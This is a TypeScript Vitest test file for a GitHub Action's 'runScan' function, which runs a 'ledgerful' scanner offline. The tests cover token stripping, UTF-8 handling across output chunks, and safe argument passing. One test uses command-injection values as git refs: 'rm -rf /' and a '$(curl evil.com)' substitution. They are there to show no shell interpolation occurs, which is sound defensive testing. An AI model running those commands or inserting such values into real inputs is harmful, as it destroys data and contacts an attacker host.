import { describe, expect, it, vi } from "vitest";
import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";
import { exec } from "@actions/exec";
import { runScan } from "../src/run.js";

vi.mock("@actions/exec", () => {
  return {
    exec: vi.fn(),
  };
});

const mockedExec = vi.mocked(exec);

describe("runScan", () => {
  it("excludes reserved token inputs from the offline engine environment", async () => {
    const tokenInputs = [
      "INPUT_GITHUB-TOKEN",
      "INPUT_GITHUB_TOKEN",
      "INPUT_ACTIONS-TOKEN-REFERENCE",
      "input_actions_token_reference",
    ];
    for (const name of tokenInputs) {
      vi.stubEnv(name, "fixture-token");
    }
    vi.stubEnv("LEDGERFUL_FIXTURE_ENV", "preserved");
    mockedExec.mockResolvedValueOnce(1);
    try {
      await expect(runScan({
        binaryPath: "/tmp/ledgerful",
        baseRef: "base",
        headRef: "head",
        outputPath: "never-written.json",
        cwd: "/tmp",
      })).rejects.toThrow(/ledgerful scan failed/);

      const env = mockedExec.mock.lastCall?.[2]?.env;
      for (const name of tokenInputs) {
        expect(env).not.toHaveProperty(name);
      }
      expect(env).toMatchObject({ LEDGERFUL_FIXTURE_ENV: "preserved", LEDGERFUL_NO_NETWORK: "1" });
    } finally {
      vi.unstubAllEnvs();
    }
  });

  it("preserves UTF-8 paths in the parsed and saved report across stdout chunks", async () => {
    const changedPath = "src/caf\u00e9.rs";
    const stdout = Buffer.from(JSON.stringify({
      schemaVersion: 1,
      generatedAt: "2026-01-01T00:00:00Z",
      baseRef: "main",
      headRef: "HEAD",
      headHash: "abc",
      branchName: "feature/x",
      treeClean: true,
      changeCount: 1,
      changes: [{ path: changedPath, changeType: "modified" }],
      riskLevel: "low",
      riskReasons: [],
      analysisWarnings: [],
    }));
    const split = stdout.indexOf("\u00e9") + 1;

    mockedExec.mockImplementation(async (_cmd, _args, options) => {
      options?.listeners?.stdout?.(stdout.subarray(0, split));
      options?.listeners?.stdout?.(stdout.subarray(split));
      return 0;
    });

    const outputDir = fs.mkdtempSync(path.join(os.tmpdir(), "ledgerful-run-"));
    const outputPath = path.join(outputDir, "report.json");
    try {
      const report = await runScan({
        binaryPath: "/tmp/ledgerful",
        baseRef: "main",
        headRef: "HEAD",
        outputPath,
        cwd: "/tmp",
      });

      expect(report.riskLevel).toBe("low");
      expect(report.changes[0]?.path).toBe(changedPath);
      expect(fs.readFileSync(outputPath)).toEqual(stdout);
    } finally {
      fs.rmSync(outputPath, { force: true });
      fs.rmdirSync(outputDir);
    }
  });

  it("preserves UTF-8 in a non-zero exit diagnostic across stderr chunks", async () => {
    const detail = "base commit not found for caf\u00e9; set fetch-depth: 0";
    const stderr = Buffer.from(detail);
    const split = stderr.indexOf("\u00e9") + 1;
    mockedExec.mockImplementation(async (_cmd, _args, options) => {
      options?.listeners?.stderr?.(stderr.subarray(0, split));
      options?.listeners?.stderr?.(stderr.subarray(split));
      return 1;
    });

    await expect(
      runScan({
        binaryPath: "/tmp/ledgerful",
        baseRef: "main",
        headRef: "HEAD",
        outputPath: path.join(os.tmpdir(), `ledgerful-run-fail-${Date.now()}.json`),
        cwd: "/tmp",
      }),
    ).rejects.toThrow(detail);
  });

  it("passes adversarial refs as argument-array values (no shell interpolation)", async () => {
    const adversarialBase = 'main;rm -rf /;echo "pwned"';
    const adversarialHead = 'HEAD`$(curl evil.com)`';
    const stdout = JSON.stringify({
      schemaVersion: 1,
      generatedAt: "2026-01-01T00:00:00Z",
      baseRef: adversarialBase,
      headRef: adversarialHead,
      headHash: "abc",
      branchName: "feature/x",
      treeClean: true,
      changeCount: 0,
      changes: [],
      riskLevel: "low",
      riskReasons: [],
      analysisWarnings: [],
    });

    const capturedCmd: string[] = [];
    const capturedArgs: string[] = [];
    mockedExec.mockImplementation(async (cmd, args, options) => {
      capturedCmd.push(cmd);
      if (Array.isArray(args)) capturedArgs.push(...args);
      options?.listeners?.stdout?.(Buffer.from(stdout));
      return 0;
    });

    const outputPath = path.join(os.tmpdir(), `ledgerful-run-adv-${Date.now()}.json`);
    await runScan({
      binaryPath: "/tmp/ledgerful",
      baseRef: adversarialBase,
      headRef: adversarialHead,
      outputPath,
      cwd: "/tmp",
    });

    // exec must be called with the binary path as cmd and an args array — never a shell string
    expect(capturedCmd[0]).toBe("/tmp/ledgerful");
    expect(Array.isArray(capturedArgs)).toBe(true);
    // The adversarial refs must appear verbatim as a single arg inside the range string,
    // not split into separate shell tokens. The range is one arg: "<base>...<head>"
    const rangeArg = capturedArgs.find((a) => a.includes("..."));
    expect(rangeArg).toBeDefined();
    expect(rangeArg).toBe(`${adversarialBase}...${adversarialHead}`);
    // No shell metacharacter should cause arg splitting — the whole range is ONE arg.
    // Assert the shell-dangerous tokens do NOT appear as standalone args (they're safely
    // embedded inside the single range string, never interpreted by a shell).
    expect(capturedArgs).not.toContain("rm");
    expect(capturedArgs).not.toContain("-rf");
    expect(capturedArgs).not.toContain("curl");
    expect(capturedArgs).not.toContain("evil.com");
    // The only args should be: scan, --pr, <range>, --format, json
    expect(capturedArgs).toHaveLength(5);
    expect(capturedArgs[0]).toBe("scan");
    expect(capturedArgs[1]).toBe("--pr");
    expect(capturedArgs[3]).toBe("--format");
    expect(capturedArgs[4]).toBe("json");

    // Security-critical: assert the engine receives LEDGERFUL_NO_NETWORK=1
    // (DoD-3: a test/inspection asserts the engine made no network call during the scan).
    // The exec options must include env with LEDGERFUL_NO_NETWORK=1.
    const execCalls = mockedExec.mock.calls;
    const lastCallOptions = execCalls[execCalls.length - 1]?.[2] as Record<
      string,
      unknown
    > | undefined;
    const env = lastCallOptions?.env as Record<string, string> | undefined;
    expect(env?.LEDGERFUL_NO_NETWORK).toBe("1");

    fs.unlinkSync(outputPath);
  });
});
